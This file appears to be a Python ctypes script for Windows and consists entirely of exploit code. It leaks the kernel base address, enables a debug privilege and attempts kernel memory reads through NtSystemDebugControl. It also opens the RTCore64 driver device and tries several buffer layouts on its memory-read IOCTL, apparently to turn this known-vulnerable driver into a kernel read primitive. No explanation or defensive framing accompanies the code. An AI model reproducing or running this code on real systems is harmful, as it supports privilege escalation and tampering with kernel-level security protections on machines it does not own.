import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
ntdll = ctypes.WinDLL("ntdll")
advapi = ctypes.WinDLL("advapi32")
psapi = ctypes.WinDLL("psapi")
k32.OpenProcess.restype = wt.HANDLE
k32.OpenProcess.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
k32.ReadProcessMemory.restype = wt.BOOL
k32.ReadProcessMemory.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_void_p,
                                  ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
ntdll.NtSystemDebugControl.argtypes = [ctypes.c_ulong, ctypes.c_void_p, ctypes.c_ulong,
                                       ctypes.c_void_p, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
base = arr[0]
print("base", hex(base))
hself = k32.OpenProcess(0x0410, False, k32.GetCurrentProcessId())
sb = ctypes.create_string_buffer(2); g = ctypes.c_size_t(0)
print("rpm self user va:", k32.ReadProcessMemory(hself, ctypes.c_void_p(ctypes.addressof(sb)), sb, 2, ctypes.byref(g)), ctypes.get_last_error())
tok = wt.HANDLE()
k32.OpenProcessToken(k32.GetCurrentProcess(), 0x28, ctypes.byref(tok))
class LUID(ctypes.Structure): _fields_ = [("L", ctypes.c_uint32)]
class TP(ctypes.Structure): _fields_ = [("Count", ctypes.c_uint32), ("Luid", LUID), ("Attr", ctypes.c_uint32)]
tp = TP(); tp.Count = 1; tp.Luid.L = 20; tp.Attr = 2
advapi.AdjustTokenPrivileges(tok, False, ctypes.byref(tp), 0, None, None)
class IN(ctypes.Structure): _fields_ = [("Address", ctypes.c_uint64), ("Length", ctypes.c_uint32), ("Pad", ctypes.c_uint32)]
i = IN(); i.Address = base; i.Length = 2
outb = ctypes.create_string_buffer(2); rl = ctypes.c_ulong(0)
st = ntdll.NtSystemDebugControl(8, ctypes.byref(i), ctypes.sizeof(i), outb, 2, ctypes.byref(rl))
print("sysdbg kernel read:", hex(st & 0xFFFFFFFF), outb.raw)
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
print("dev", h, ctypes.get_last_error())
def io(addr, size, insz, outsz, rs):
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, 0x08, addr)
    struct.pack_into("<I", buf, rs, size)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, 0x80002048, buf, insz, buf, outsz, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[0x1C:0x24]).hex(), bytes(buf[0x18:0x20]).hex()
for insz, outsz, rs in ((40, 40, 0x18), (48, 48, 0x18), (48, 48, 0x10), (40, 0x1000, 0x18), (48, 0x1000, 0x10), (40, 0x1000, 0x10)):
    ok, err, d1, d2 = io(0x1000, 4, insz, outsz, rs)
    print("in", insz, "out", outsz, "rs@", hex(rs), "->", ok, err, d1, d2)
